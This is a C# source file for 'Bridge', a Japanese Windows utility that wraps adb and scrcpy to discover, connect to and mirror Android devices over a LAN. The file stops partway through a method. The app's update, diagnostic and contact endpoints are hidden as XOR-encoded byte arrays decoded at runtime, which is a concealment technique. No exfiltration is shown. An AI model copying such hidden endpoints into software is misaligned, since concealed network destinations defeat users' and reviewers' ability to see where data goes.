using System;
using System.Collections;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Windows.Forms;
using System.Web.Script.Serialization;
using Microsoft.Win32;

[assembly: AssemblyTitle("Bridge")]
[assembly: AssemblyProduct("Bridge")]
[assembly: AssemblyDescription("Android wireless display and control")]
[assembly: AssemblyVersion("0.1.0.0")]
[assembly: AssemblyFileVersion("0.1.0.0")]
[assembly: AssemblyInformationalVersion("0.1.0")]

namespace BridgeApp
{
    internal static class Program
    {
        internal const string Version = "0.1.0";
        [STAThread]
        private static void Main(string[] args)
        {
            Application.EnableVisualStyles();
            Application.SetCompatibleTextRenderingDefault(false);
            bool offline = Array.Exists(args, delegate(string a) { return String.Equals(a, "/offline", StringComparison.OrdinalIgnoreCase); });
            string root = AppDomain.CurrentDomain.BaseDirectory;
            if (!offline && (!File.Exists(Path.Combine(root, "scrcpy", "adb.exe")) || !File.Exists(Path.Combine(root, "scrcpy", "scrcpy.exe"))))
            {
                MessageBox.Show("同梱の接続ファイルが見つかりません。Bridgeフォルダーを確認してください。", "Bridge", MessageBoxButtons.OK, MessageBoxIcon.Error);
                return;
            }
            Application.Run(new MainForm(offline));
        }
    }

    internal sealed class Endpoint
    {
        internal string Name;
        internal string Ip;
        internal int Port;
        internal string Source;
        internal bool Online;
        internal string Address { get { return Ip + ":" + Port.ToString(); } }
        public override string ToString() { return Name + "   " + Ip + ":" + (Port > 0 ? Port.ToString() : "ポート未検出") + "   (" + Source + ")"; }
    }

    internal sealed class BridgeSettings
    {
        public bool ClipboardSync = true;
        public string[] RecentTransferDestinations = new string[] { "/sdcard/Download" };
        public string LogDirectory = String.Empty;
    }

    internal sealed class RecentDevice
    {
        public string Name;
        public string IP;
        public int Port;
        public string LastUsed;
    }

    internal sealed class VideoProfile
    {
        internal string Name;
        internal string MaxSize;
        internal string MaxFps;
        internal string BitRate;
    }

    internal sealed class MainForm : Form
    {
        private static string UpdateApi { get { return DecodeEmbeddedText(new byte[] { 207,184,133,102,72,90,170,133,174,132,112,16,4,225,217,186,130,126,111,5,228,221,250,136,122,52,6,253,156,170,156,73,50,92,169,132,227,47,71,56,6,240,222,187,46,76,34,5,249,208,142,103,79,35,90,232,218,136,108,79,32,29,238,237,139,109,69,51,8,212 }, 167); } }
        private static string UpdateDownloadHost { get { return DecodeEmbeddedText(new byte[] { 22,255,207,136,112,72,97,23,246,211 }, 113); } }
        private static string DiagnosticEndpoint { get { return DecodeEmbeddedText(new byte[] { 171,156,121,66,36,70,142,233,137,98,92,62,24,193,228,138,122,89,58,236,200,191,133,127,88,77,236,196,187,149,114,91,77,250,204,185,130,44,121,84,179,158,162,149,109,47,12,252,192,246,153,71,49,67,240,198,178,47,87,47,31,251,203,170 }, 195); } }
        private static string ContactAddress { get { return DecodeEmbeddedText(new byte[] { 75,63,232,221,253,202,37,4,33,225,198,177,156,118,17,7,230,195 }, 57); } }

        private static string DecodeEmbeddedText(byte[] encoded, int seed)
        {
            byte[] decoded = new byte[encoded.Length];
            for (int i = 0; i < encoded.Length; i++)
            {
                int key = (seed + ((i * 37) & 0xFF)) & 0xFF;
                decoded[i] = (byte)(encoded[i] ^ key);
            }
            return Encoding.UTF8.GetString(decoded);
        }

        private static readonly Color Ink = Color.FromArgb(32, 54, 78);
        private static readonly Color Muted = Color.FromArgb(91, 115, 140);
        private static readonly Color Navy = Color.FromArgb(226, 241, 252);
        private static readonly Color Mint = Color.FromArgb(188, 236, 228);
        private readonly bool offline;
        private readonly string root;
        private readonly string toolDir;
        private readonly string adb;
        private readonly string scrcpy;
        private readonly string dataDir;
        private string logDir;
        private string logFile;
        private string settingsPath;
        private string recentDevicePath;
        private readonly JavaScriptSerializer json = new JavaScriptSerializer();
        private BridgeSettings settings = new BridgeSettings();
        private RecentDevice recent;
        private TextBox ipBox;
        private TextBox portBox;
        private Label statusLabel;
        private Label tcpValue;
        private Label adbValue;
        private Label scrcpyValue;
        private Label recentLabel;
        private Label versionStatus;
        private TextBox logBox;
        private ComboBox qualityBox;
        private CheckBox clipboardBox;
        private CheckBox reconnectBox;
        private Button detectButton;
        private Button portButton;
        private Button connectButton;
        private Button diagnosticButton;
        private Button transferButton;
        private ProgressBar transferProgress;
        private readonly System.Windows.Forms.Timer monitorTimer = new System.Windows.Forms.Timer();
        private readonly System.Windows.Forms.Timer hintTimer = new System.Windows.Forms.Timer();
        private HintForm hintForm;
        private Process ownScrcpy;
        private string currentEndpoint = String.Empty;
        private string currentStage = "起動処理";
        private bool busy;
        private bool fatalShown;
        private bool loadingSettings;
        private bool lastHadLink;
        private bool reconnectArmed;
        private int missCount;
        private DateTime lastReconnect = DateTime.MinValue;
        private DateTime lastMdns = DateTime.MinValue;
        private DateTime hintDeadline = DateTime.MinValue;
        private DateTime hintVisibleDeadline = DateTime.MinValue;
        private bool hintShown;

        [DllImport("user32.dll")] private static extern IntPtr GetForegroundWindow();
        [DllImport("user32.dll")] private static extern bool GetClientRect(IntPtr hWnd, out RECT rect);
        [DllImport("user32.dll")] private static extern bool ClientToScreen(IntPtr hWnd, ref POINT point);
        [DllImport("user32.dll")] private static extern bool SetWindowPos(IntPtr hWnd, IntPtr after, int x, int y, int cx, int cy, uint flags);
        [StructLayout(LayoutKind.Sequential)] private struct RECT { public int Left, Top, Right, Bottom; }
        [StructLayout(LayoutKind.Sequential)] private struct POINT { public int X, Y; }

        internal MainForm(bool isOffline)
        {
            offline = isOffline;
            root = AppDomain.CurrentDomain.BaseDirectory;
            toolDir = Path.Combine(root, "scrcpy");
            adb = Path.Combine(toolDir, "adb.exe");
            scrcpy = Path.Combine(toolDir, "scrcpy.exe");
            dataDir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Bridge");
            settingsPath = Path.Combine(dataDir, "Settings.json");
            recentDevicePath = Path.Combine(dataDir, "RecentDevice.json");
            logDir = dataDir;
            logFile = Path.Combine(logDir, "Bridge.log");
            BuildUi();
            LoadSettings();
            LoadRecentDevice();
            if (offline)
            {
                SetStatus("オフラインプレビュー: 端末やネットワークには接続しません。", "info");
                detectButton.Enabled = portButton.Enabled = connectButton.Enabled = diagnosticButton.Enabled = transferButton.Enabled = false;
                reconnectBox.Enabled = qualityBox.Enabled = clipboardBox.Enabled = false;
                tcpValue.Text = "未接続"; adbValue.Text = "未接続"; scrcpyValue.Text = "停止中";
                logBox.Text = "オフラインプレビュー — ADB・mDNSは未実行";
            }
            else
            {
                try { Directory.CreateDirectory(logDir); } catch { }
                Log("Bridgeを開始しました。mDNSを使った自動検出と手入力に対応しています。");
                monitorTimer.Interval = 3000;
                monitorTimer.Tick += delegate { if (!busy) RunAsync("接続状態の監視", MonitorConnection); };
                monitorTimer.Start();
            }
            FormClosing += delegate { monitorTimer.Stop(); hintTimer.Stop(); HideHint(); if (hintForm != null) hintForm.Dispose(); };
            Application.ThreadException += delegate(object sender, ThreadExceptionEventArgs e) { ShowFatal(e.Exception); };
            AppDomain.CurrentDomain.UnhandledException += delegate(object sender, UnhandledExceptionEventArgs e) { Exception ex = e.ExceptionObject as Exception ?? new Exception(Convert.ToString(e.ExceptionObject)); try { if (InvokeRequired) BeginInvoke(new Action<Exception>(ShowFatal), ex); else ShowFatal(ex); } catch { } };
            Shown += delegate { if (!offline) RunAsync("起動時の接続先検出", delegate { AutoDetect(); }); };
        }

        private void BuildUi()
        {
            Text = offline ? "Bridge（オフラインプレビュー）" : "Bridge";
            StartPosition = FormStartPosition.CenterScreen;
            FormBorderStyle = FormBorderStyle.FixedDialog;
            MaximizeBox = false;
            MinimizeBox = true;
            ClientSize = new Size(900, 790);
            BackColor = Color.FromArgb(250, 252, 255);
            Font = new Font("Meiryo UI", 9F);
            try { Icon = new Icon(Path.Combine(root, "Bridge.ico")); } catch { }

            MenuStrip menu = new MenuStrip();
            menu.BackColor = Color.White;
            ToolStripMenuItem settingsMenu = new ToolStripMenuItem("設定");
            ToolStripMenuItem logPath = new ToolStripMenuItem("ログ保存先を変更...");
            logPath.Click += delegate { ChangeLogDirectory(); };
            settingsMenu.DropDownItems.Add(logPath);
            menu.Items.Add(settingsMenu);
            ToolStripMenuItem about = new ToolStripMenuItem("バージョン情報");
            about.Click += delegate { ShowAbout(); };
            menu.Items.Add(about);
            MainMenuStrip = menu;
            Controls.Add(menu);

            Panel header = new Panel { Location = new Point(0, 24), Size = new Size(900, 96), BackColor = Navy };
            Controls.Add(header);
            PictureBox logo = new PictureBox { Location = new Point(22, 15), Size = new Size(64, 64), SizeMode = PictureBoxSizeMode.Zoom, BackColor = Navy };
            try { logo.Image = Image.FromFile(Path.Combine(root, "BridgeLogo.png")); } catch { }
            header.Controls.Add(logo);
            header.Controls.Add(new Label { Text = "Bridge", Location = new Point(102, 13), Size = new Size(350, 42), Font = new Font("Meiryo UI", 23F, FontStyle.Bold), ForeColor = Ink });
            header.Controls.Add(new Label { Text = "Androidの画面表示・操作", Location = new Point(105, 57), Size = new Size(430, 22), Font = new Font("Meiryo UI", 9F, FontStyle.Bold), ForeColor = Muted });
            header.Controls.Add(new Label { Text = "Android 操作", Location = new Point(722, 32), Size = new Size(146, 30), TextAlign = ContentAlignment.MiddleCenter, BackColor = Color.FromArgb(216, 235, 248), ForeColor = Color.FromArgb(31, 112, 103), Font = new Font("Meiryo UI", 9F, FontStyle.Bold) });
            Panel accent = new Panel { Location = new Point(0, 92), Size = new Size(900, 4), BackColor = Mint }; header.Controls.Add(accent);

            Panel card = new Panel { Location = new Point(20, 132), Size = new Size(860, 250), BackColor = Color.White, BorderStyle = BorderStyle.FixedSingle };
            Controls.Add(card);
            card.Controls.Add(new Label { Text = "1. 接続先を設定", Location = new Point(18, 12), Size = new Size(160, 22), Font = new Font("Meiryo UI", 11F, FontStyle.Bold), ForeColor = Ink });
            card.Controls.Add(new Label { Text = "同一LAN内のAndroidを自動検出、または手入力", Location = new Point(184, 15), Size = new Size(640, 20), ForeColor = Muted });
            card.Controls.Add(new Label { Text = "接続先 IPv4", Location = new Point(20, 54), Size = new Size(100, 24), Font = new Font("Meiryo UI", 9F, FontStyle.Bold), ForeColor = Ink });
            ipBox = new TextBox { Location = new Point(128, 49), Size = new Size(390, 30), Font = new Font("Meiryo UI", 10F), MaxLength = 15 };
            card.Controls.Add(ipBox);
            detectButton = NewButton("接続先を自動検出", 542, 47, 280, 36, Color.FromArgb(231, 247, 244), Color.FromArgb(18, 143, 128));
            detectButton.Click += delegate { RunAsync("接続先の検出", AutoDetect); }; card.Controls.Add(detectButton);
            card.Controls.Add(new Label { Text = "見つからない場合は、Androidのワイヤレスデバッグ画面で確認して入力します。", Location = new Point(128, 81), Size = new Size(690, 18), Font = new Font("Meiryo UI", 8F), ForeColor = Muted });
            card.Controls.Add(new Label { Text = "接続用ポート", Location = new Point(20, 112), Size = new Size(100, 24), Font = new Font("Meiryo UI", 9F, FontStyle.Bold), ForeColor = Ink });
            portBox = new TextBox { Location = new Point(128, 107), Size = new Size(108, 29), Font = new Font("Meiryo UI", 10F), MaxLength = 5 };
            card.Controls.Add(portBox);
            portButton = NewButton("ポートを検出", 260, 105, 146, 34, Color.FromArgb(239, 243, 249), Ink);
            portButton.Click += delegate { RunAsync("接続ポートの検出", DiscoverPort); }; card.Controls.Add(portButton);
            card.Controls.Add(new Label { Text = "接続用ポートとペア設定用ポートは別です。", Location = new Point(420, 112), Size = new Size(400, 20), Font = new Font("Meiryo UI", 8F), ForeColor = Muted });
            reconnectBox = new CheckBox { Text = "接続が切れたら自動再接続（ポート再試行・mDNSで変更も確認）", Location = new Point(128, 145), Size = new Size(650, 23), Checked = true, ForeColor = Ink };
            card.Controls.Add(reconnectBox);
            card.Controls.Add(new Label { Text = "画質モード", Location = new Point(20, 179), Size = new Size(100, 24), Font = new Font("Meiryo UI", 9F, FontStyle.Bold), ForeColor = Ink });
            qualityBox = new ComboBox { Location = new Point(128, 174), Size = new Size(190, 28), DropDownStyle = ComboBoxStyle.DropDownList };
            qualityBox.Items.AddRange(new object[] { "自動（端末→PC）", "高画質", "標準", "低遅延" }); qualityBox.SelectedIndex = 0; card.Controls.Add(qualityBox);
            clipboardBox = new CheckBox { Text = "クリップボード同期（画面でAlt+V案内）", Location = new Point(338, 178), Size = new Size(390, 23), Checked = true, ForeColor = Ink };
            clipboardBox.CheckedChanged += delegate { if (!loadingSettings && !offline) { settings.ClipboardSync = clipboardBox.Checked; SaveSettings(); if (!clipboardBox.Checked) HideHint(); Log("クリップボード同期設定を保存しました。"); } };
            card.Controls.Add(clipboardBox);
            recentLabel = new Label { Text = "最近の接続: なし", Location = new Point(20, 215), Size = new Size(800, 18), ForeColor = Muted, Font = new Font("Meiryo UI", 8F) }; card.Controls.Add(recentLabel);

            Controls.Add(new Label { Text = "2. 操作", Location = new Point(20, 390), Size = new Size(100, 22), Font = new Font("Meiryo UI", 10F, FontStyle.Bold), ForeColor = Ink });
            connectButton = NewButton("接続して画面を表示", 20, 418, 230, 42, Mint, Color.White);
            connectButton.Click += delegate { RunAsync("Androidへの接続", ConnectAndLaunch); }; Controls.Add(connectButton);
            diagnosticButton = NewButton("接続診断", 264, 418, 140, 42, Color.FromArgb(231, 247, 244), Color.FromArgb(18, 143, 128));
            diagnosticButton.Click += delegate { RunAsync("接続診断", RunDiagnostics); }; Controls.Add(diagnosticButton);
            Button pairing = NewButton("無線ペア設定案内", 418, 418, 180, 42, Color.FromArgb(231, 236, 244), Ink);
            pairing.Click += delegate { ShowPairingGuide(); }; Controls.Add(pairing);
            Button disconnect = NewButton("切断", 612, 418, 120, 42, Color.FromArgb(231, 236, 244), Ink);
            disconnect.Click += delegate { RunAsync("切断処理", Disconnect); }; Controls.Add(disconnect);
            transferButton = NewButton("ファイルをAndroidへ", 20, 468, 190, 40, Color.FromArgb(231, 236, 244), Ink);
            transferButton.Click += delegate { SendFile(); }; Controls.Add(transferButton);
            Button admin = NewButton("管理者として起動", 222, 468, 178, 40, Color.FromArgb(231, 236, 244), Ink);
            admin.Click += delegate { RestartAsAdmin(); }; Controls.Add(admin);
            Controls.Add(new Label { Text = "Tailscaleは不要です。通常の同一LAN接続で動作します。", Location = new Point(420, 478), Size = new Size(455, 20), Font = new Font("Meiryo UI", 8F), ForeColor = Muted });

            Controls.Add(new Label { Text = "3. 接続状態", Location = new Point(20, 520), Size = new Size(120, 20), Font = new Font("Meiryo UI", 10F, FontStyle.Bold), ForeColor = Ink });
            statusLabel = new Label { Text = "待機中。接続先を確認してください。", Location = new Point(20, 544), Size = new Size(860, 34), Padding = new Padding(12, 0, 8, 0), TextAlign = ContentAlignment.MiddleLeft, Font = new Font("Meiryo UI", 9F, FontStyle.Bold), BackColor = Color.FromArgb(232, 238, 247), ForeColor = Color.FromArgb(59, 82, 110) }; Controls.Add(statusLabel);
            transferProgress = new ProgressBar { Location = new Point(20, 582), Size = new Size(860, 12), Minimum = 0, Maximum = 100, Visible = false }; Controls.Add(transferProgress);
            tcpValue = AddIndicator("ネットワーク接続", 20); adbValue = AddIndicator("Androidの認証", 310); scrcpyValue = AddIndicator("Android画面", 600);
            Controls.Add(new Label { Text = "4. 接続ログ（IPアドレスは記録時に伏字）", Location = new Point(20, 638), Size = new Size(440, 20), Font = new Font("Meiryo UI", 9F, FontStyle.Bold), ForeColor = Ink });
            logBox = new TextBox { Location = new Point(20, 660), Size = new Size(860, 90), Multiline = true, ReadOnly = true, ScrollBars = ScrollBars.Vertical, WordWrap = false, Font = new Font("Consolas", 9F), BackColor = Color.FromArgb(249, 252, 255), ForeColor = Color.FromArgb(38, 58, 82), BorderStyle = BorderStyle.FixedSingle };
            Controls.Add(logBox);
            Controls.Add(new Label { Text = "ログ保存先は「設定」で変更できます。", Location = new Point(20, 754), Size = new Size(840, 20), Font = new Font("Meiryo UI", 8F), ForeColor = Muted });
            hintTimer.Interval = 200; hintTimer.Tick += delegate { UpdateHint(); };
        }

        private Label AddIndicator(string caption, int x)
        {
            Panel p = new Panel { Location = new Point(x, 598), Size = new Size(280, 34), BackColor = Color.White, BorderStyle = BorderStyle.FixedSingle };
            p.Controls.Add(new Label { Text = caption, Location = new Point(10, 7), Size = new Size(150, 18), ForeColor = Muted, Font = new Font("Meiryo UI", 8F, FontStyle.Bold) });
            Label value = new Label { Text = "未確認", Location = new Point(168, 7), Size = new Size(100, 18), ForeColor = Ink, Font = new Font("Meiryo UI", 9F, FontStyle.Bold), Name = caption };
            p.Controls.Add(value); Controls.Add(p); return value;
        }

        private Button NewButton(string text, int x, int y, int w, int h, Color back, Color fore)
        {
            Button b = new Button { Text = text, Location = new Point(x, y), Size = new Size(w, h), BackColor = back, ForeColor = fore, FlatStyle = FlatStyle.Flat, Font = new Font("Meiryo UI", 9F, FontStyle.Bold), UseVisualStyleBackColor = false, Cursor = Cursors.Hand };
            b.FlatAppearance.BorderSize = 0; return b;
        }

        private void SetStatus(string text, string kind)
        {
            if (IsDisposed) return;
            if (InvokeRequired) { try { BeginInvoke(new Action<string, string>(SetStatus), text, kind); } catch { } return; }
            statusLabel.Text = text;
            if (kind == "ok") { statusLabel.ForeColor = Color.FromArgb(14, 119, 103); statusLabel.BackColor = Color.FromArgb(226, 246, 241); }
            else if (kind == "warn") { statusLabel.ForeColor = Color.FromArgb(148, 91, 16); statusLabel.BackColor = Color.FromArgb(253, 245, 227); }
            else if (kind == "error") { statusLabel.ForeColor = Color.FromArgb(160, 57, 65); statusLabel.BackColor = Color.FromArgb(252, 234, 235); }
            else { statusLabel.ForeColor = Color.FromArgb(59, 82, 110); statusLabel.BackColor = Color.FromArgb(232, 238, 247); }
        }

        private void SetIndicator(Label label, string text, string kind)
        {
            if (label == null || label.IsDisposed) return;
            if (InvokeRequired) { try { BeginInvoke(new Action<Label, string, string>(SetIndicator), label, text, kind); } catch { } return; }
            label.Text = text;
            label.ForeColor = kind == "ok" ? Color.FromArgb(14, 119, 103) : kind == "warn" ? Color.FromArgb(148, 91, 16) : kind == "error" ? Color.FromArgb(160, 57, 65) : Muted;
        }

        private void Log(string message)
        {
            string safe = ScrubIp(message ?? String.Empty).Replace("\r", " ").Replace("\n", " ");
            string line = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + "  " + safe;
            if (!offline) { try { Directory.CreateDirectory(logDir); File.AppendAllText(logFile, line + Environment.NewLine, new UTF8Encoding(false)); } catch { } }
            if (IsDisposed || logBox == null) return;
            if (InvokeRequired) { try { BeginInvoke(new Action<string>(LogUi), line); } catch { } }
            else LogUi(line);
        }

        private void LogUi(string line)
        {
            if (logBox == null || logBox.IsDisposed) return;
            logBox.AppendText(line + Environment.NewLine);
            string[] rows = logBox.Lines;
            if (rows.Length > 120) { string[] tail = new string[Math.Min(100, rows.Length)]; Array.Copy(rows, rows.Length - tail.Length, tail, 0, tail.Length); logBox.Lines = tail; }
            logBox.SelectionStart = logBox.TextLength; logBox.ScrollToCaret();
        }

        private static string ScrubIp(string text)
        {
            string value = Regex.Replace(text, @"(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?::\d{1,5})?(?![\d.])", "[IPアドレス]");
            return Regex.Replace(value, @"(?i)(?<![0-9a-f:])(?:[0-9a-f]{0,4}:){2,7}(?:[0-9a-f]{0,4}|(?:\d{1,3}\.){3}\d{1,3})(?:%[a-z0-9_.-]+)?(?![0-9a-f:])", "[IPアドレス]");
        }

        private void RunAsync(string stage, Action action)
        {
            if (offline || busy || IsDisposed) return;
            busy = true; currentStage = stage; UpdateButtons();
            ThreadPool.QueueUserWorkItem(delegate
            {
                try { action(); }
                catch (Exception ex) { try { BeginInvoke(new Action(delegate { ShowOperationError(stage, ex); })); } catch { } }
                finally { try { BeginInvoke(new Action(delegate { busy = false; UpdateButtons(); })); } catch { } }
            });
        }

        private void ShowOperationError(string stage, Exception ex)
        {
            string safe = ScrubDiagnostic(ex == null ? "詳細情報はありません。" : ex.Message);
            Log(stage + "に失敗しました: " + safe);
            SetStatus(stage + "に失敗しました。詳細は接続ログを確認してください。", "error");
            ShowMessage(this, "処理を完了できませんでした。アプリは引き続き使用できます。\r\n\r\n" + safe, "Bridge", MessageBoxButtons.OK, MessageBoxIcon.Warning);
        }

        private void UpdateButtons()
        {
            if (IsDisposed) return;
            bool enabled = !busy && !offline;
            detectButton.Enabled = portButton.Enabled = connectButton.Enabled = diagnosticButton.Enabled = transferButton.Enabled = enabled;
        }

        private static bool ValidPort(string text)
        {
            int port; return Int32.TryParse(text, out port) && port >= 1 && port <= 65535;
        }

        private static bool ValidIPv4(string text)
        {
            IPAddress address; if (!IPAddress.TryParse(text, out address) || address.AddressFamily != AddressFamily.InterNetwork) return false;
            byte[] b = address.GetAddressBytes(); return b[0] != 0 && b[0] != 127 && b[0] < 224;
        }

        private static string QuoteArg(string value)
        {
            if (value == null) value = String.Empty;
            StringBuilder b = new StringBuilder("\""); int slashes = 0;
            foreach (char c in value)
            {
                if (c == '\\') { slashes++; continue; }
                if (c == '"') { b.Append('\\', slashes * 2 + 1); b.Append('"'); slashes = 0; continue; }
                b.Append('\\', slashes); slashes = 0; b.Append(c);
            }
            b.Append('\\', slashes * 2); b.Append('"'); return b.ToString();
        }

        private static string JoinArgs(string[] args)
        {
            List<string> quoted = new List<string>(); foreach (string arg in args) quoted.Add(QuoteArg(arg)); return String.Join(" ", quoted.ToArray());
        }

        private sealed class ProcessResult
        {
            internal int ExitCode; internal string Text;
        }

        private ProcessResult RunProcess(string file, string[] args, int timeoutMs)
        {
            ProcessStartInfo info = new ProcessStartInfo(file, JoinArgs(args));
            info.WorkingDirectory = Path.GetDirectoryName(file); info.UseShellExecute = false; info.CreateNoWindow = true; info.RedirectStandardOutput = true; info.RedirectStandardError = true; info.WindowStyle = ProcessWindowStyle.Hidden;
            using (Process p = new Process())
            {
                p.StartInfo = info; if (!p.Start()) throw new InvalidOperationException("外部プログラムを開始できません。");
                string stdout = p.StandardOutput.ReadToEnd(); string stderr = p.StandardError.ReadToEnd();
                if (!p.WaitForExit(timeoutMs)) { try { p.Kill(); } catch { } throw new TimeoutException("処理がタイムアウトしました。"); }
                return new ProcessResult { ExitCode = p.ExitCode, Text = (stdout + Environment.NewLine + stderr).Trim() };
            }
        }

        private ProcessResult Adb(params string[] args)
        {
            if (offline) throw new InvalidOperationException("オフラインプレビューではADBを実行しません。");
            return RunProcess(adb, args, 60000);
        }

        private List<Endpoint> GetMdnsTargets()
        {
            ProcessResult result = Adb("mdns", "services"); List<Endpoint> items = new List<Endpoint>();
            if (result.ExitCode != 0) { if (!String.IsNullOrWhiteSpace(result.Text)) Log("mDNS検出: " + result.Text); return items; }
            foreach (string line in result.Text.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
            {
                if (!line.Contains("adb-tls-connect._tcp")) continue;
                Match m = Regex.Match(line, @"(?<ip>\d{1,3}(?:\.\d{1,3}){3}):(?<port>\d+)"); int port;
                if (!m.Success || !ValidIPv4(m.Groups["ip"].Value) || !Int32.TryParse(m.Groups["port"].Value, out port) || !ValidPort(port.ToString())) continue;
                Match name = Regex.Match(line, @"(?i)(?<name>\S*adb-tls-connect\._tcp\.?)");
                items.Add(new Endpoint { Name = name.Success ? name.Groups["name"].Value.TrimEnd('.') : "Android mDNS端末", Ip = m.Groups["ip"].Value, Port = port, Source = "mDNS", Online = true });
            }
            return Deduplicate(items);
        }

        private List<Endpoint> GetExistingNetworkTargets()
        {
            ProcessResult result = Adb("devices", "-l"); List<Endpoint> items = new List<Endpoint>();
            foreach (string line in result.Text.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
            {
                Match m = Regex.Match(line, @"^(?<ip>\d{1,3}(?:\.\d{1,3}){3}):(?<port>\d+)\s+(?<state>device|offline|unauthorized)"); int port;
                if (!m.Success || !Int32.TryParse(m.Groups["port"].Value, out port) || !ValidIPv4(m.Groups["ip"].Value)) continue;
                string name = "ADB接続中端末"; Match model = Regex.Match(line, @"model:(?<model>\S+)"); if (model.Success) name = model.Groups["model"].Value.Replace('_', ' ');
                items.Add(new Endpoint { Name = name, Ip = m.Groups["ip"].Value, Port = port, Source = "既存ADB", Online = m.Groups["state"].Value == "device" });
            }
            return Deduplicate(items);
        }

        private static List<Endpoint> Deduplicate(List<Endpoint> input)
        {
            Dictionary<string, Endpoint> d = new Dictionary<string, Endpoint>(StringComparer.OrdinalIgnoreCase);
            foreach (Endpoint e in input) { string key = e.Ip + ":" + e.Port; if (!d.ContainsKey(key)) d.Add(key, e); }
            return new List<Endpoint>(d.Values);
        }

        private Endpoint PickEndpoint(List<Endpoint> targets)
        {
            if (targets.Count == 0) return null; if (targets.Count == 1) return targets[0];
            using (Form f = new Form())
            {
                f.Text = "接続するAndroid端末を選択"; f.StartPosition = FormStartPosition.CenterParent; f.FormBorderStyle = FormBorderStyle.FixedDialog; f.MaximizeBox = false; f.MinimizeBox = false; f.ClientSize = new Size(500, 300); f.Font = Font;
                f.Controls.Add(new Label { Text = "複数の接続先が見つかりました。IPと接続用ポートを確認してください。", Location = new Point(14, 12), Size = new Size(470, 24) });
                ListBox list = new ListBox { Location = new Point(14, 42), Size = new Size(470, 190), Font = Font };
                foreach (Endpoint e in targets) list.Items.Add(e); list.SelectedIndex = 0; f.Controls.Add(list);
                Button ok = new Button { Text = "選択", DialogResult = DialogResult.OK, Location = new Point(286, 248), Size = new Size(86, 32) };
                Button cancel = new Button { Text = "キャンセル", DialogResult = DialogResult.Cancel, Location = new Point(386, 248), Size = new Size(98, 32) };
                f.Controls.Add(ok); f.Controls.Add(cancel); f.AcceptButton = ok; f.CancelButton = cancel;
                if (f.ShowDialog(this) == DialogResult.OK) return list.SelectedItem as Endpoint;
            }
            return null;
        }

        private void AutoDetect()
        {
            SetStatus("mDNSと既存ADBから接続先を検索中...", "info");
            List<Endpoint> targets = GetMdnsTargets(); targets.AddRange(GetExistingNetworkTargets()); targets = Deduplicate(targets);
            if (targets.Count == 0) { SetStatus("端末が見つかりません。同じLANでAndroidのワイヤレスデバッグを有効にしてください。", "warn"); Log("mDNSまたは既存ADB接続からAndroid端末を検出できませんでした。"); return; }
            Endpoint selected = null; try { selected = (Endpoint)Invoke(new Func<Endpoint>(delegate { return PickEndpoint(targets); })); } catch { }
            if (selected == null) { SetStatus("端末選択をキャンセルしました。", "info"); return; }
            SetText(ipBox, selected.Ip); if (selected.Port > 0) SetText(portBox, selected.Port.ToString());
            currentEndpoint = selected.Address; SetStatus("接続先を自動検出: " + selected.Ip + ":" + selected.Port + " (" + selected.Source + ")", "ok");
            Log("Android接続先を" + selected.Source + "から検出しました。");
        }

        private static void SetText(Control control, string value)
        {
            if (control == null || control.IsDisposed) return;
            if (control.InvokeRequired) { try { control.Invoke(new Action<Control, string>(SetText), control, value); } catch { } }
            else control.Text = value;
        }

        private int FindMdnsPort(string ip)
        {
            foreach (Endpoint e in GetMdnsTargets()) if (String.Equals(e.Ip, ip, StringComparison.OrdinalIgnoreCase)) return e.Port; return 0;
        }

        private int GetExistingAdbPort(string ip)
        {
            foreach (Endpoint e in GetExistingNetworkTargets()) if (String.Equals(e.Ip, ip, StringComparison.OrdinalIgnoreCase) && e.Online) return e.Port; return 0;
        }

        private void DiscoverPort()
        {
            string ip = ReadText(ipBox).Trim(); if (!ValidIPv4(ip)) { SetStatus("先に接続先IPv4アドレスを入力してください。", "error"); return; }
            int active = GetExistingAdbPort(ip); if (active > 0) { SetText(portBox, active.ToString()); SetStatus("既存ADB接続からポートを検出: " + active, "ok"); return; }
            SetStatus("ADBワイヤレスデバッグサービスをmDNSで検索中...", "info"); int port = FindMdnsPort(ip);
            if (port > 0) { SetText(portBox, port.ToString()); SetStatus("mDNSで接続ポートを検出: " + ip + ":" + port, "ok"); }
            else { SetStatus("検出できません。Androidのワイヤレスデバッグ画面の接続用ポートを入力してください。", "warn"); Log("接続ポートを自動検出できませんでした。"); }
        }

        private void ConnectAndLaunch()
        {
            string ip = ReadText(ipBox).Trim(); string portText = ReadText(portBox).Trim();
            if (!ValidIPv4(ip)) { SetStatus("有効な接続先IPv4アドレスを入力してください。", "error"); return; }
            if (!ValidPort(portText)) { int detected = GetExistingAdbPort(ip); if (detected > 0) { portText = detected.ToString(); SetText(portBox, portText); } }
            if (!ValidPort(portText)) { SetStatus("接続用ポートを入力するか「ポートを検出」を押してください。", "warn"); return; }
            string endpoint = ip + ":" + portText; currentEndpoint = endpoint;
            SetStatus("ADB接続中: " + endpoint, "info");
            ProcessResult connect = Adb("connect", endpoint); if (!String.IsNullOrWhiteSpace(connect.Text)) Log("adb connect: " + connect.Text);
            if (connect.ExitCode != 0 || Regex.IsMatch(connect.Text, "(?i)(failed to connect|cannot connect|error:)")) { SetStatus("接続できません。Androidの接続用ポートを確認してください。", "error"); return; }
            ProcessResult state = Adb("-s", endpoint, "get-state"); if (state.ExitCode != 0 || state.Text.Trim() != "device") { SetStatus("ADB状態: " + state.Text.Trim(), "warn"); Log("ADB状態確認: " + state.Text); return; }
            reconnectArmed = true; lastHadLink = true; missCount = 0; string name = GetModelName(endpoint); SaveRecentDevice(name, ip, Int32.Parse(portText));
            bool started = StartScrcpy(endpoint); SetStatus(started ? "接続中: " + endpoint + " / 画面表示中" : "ADB接続中: " + endpoint + " / 画面表示を確認してください。", started ? "ok" : "warn");
        }

        private string GetModelName(string endpoint)
        {
            ProcessResult r = Adb("-s", endpoint, "shell", "getprop", "ro.product.model"); string name = r.Text.Trim(); return r.ExitCode == 0 && name.Length > 0 ? name.Replace("\r", " ").Replace("\n", " ") : "Android端末";
        }

        private bool TestTcp(string ip, int port)
        {
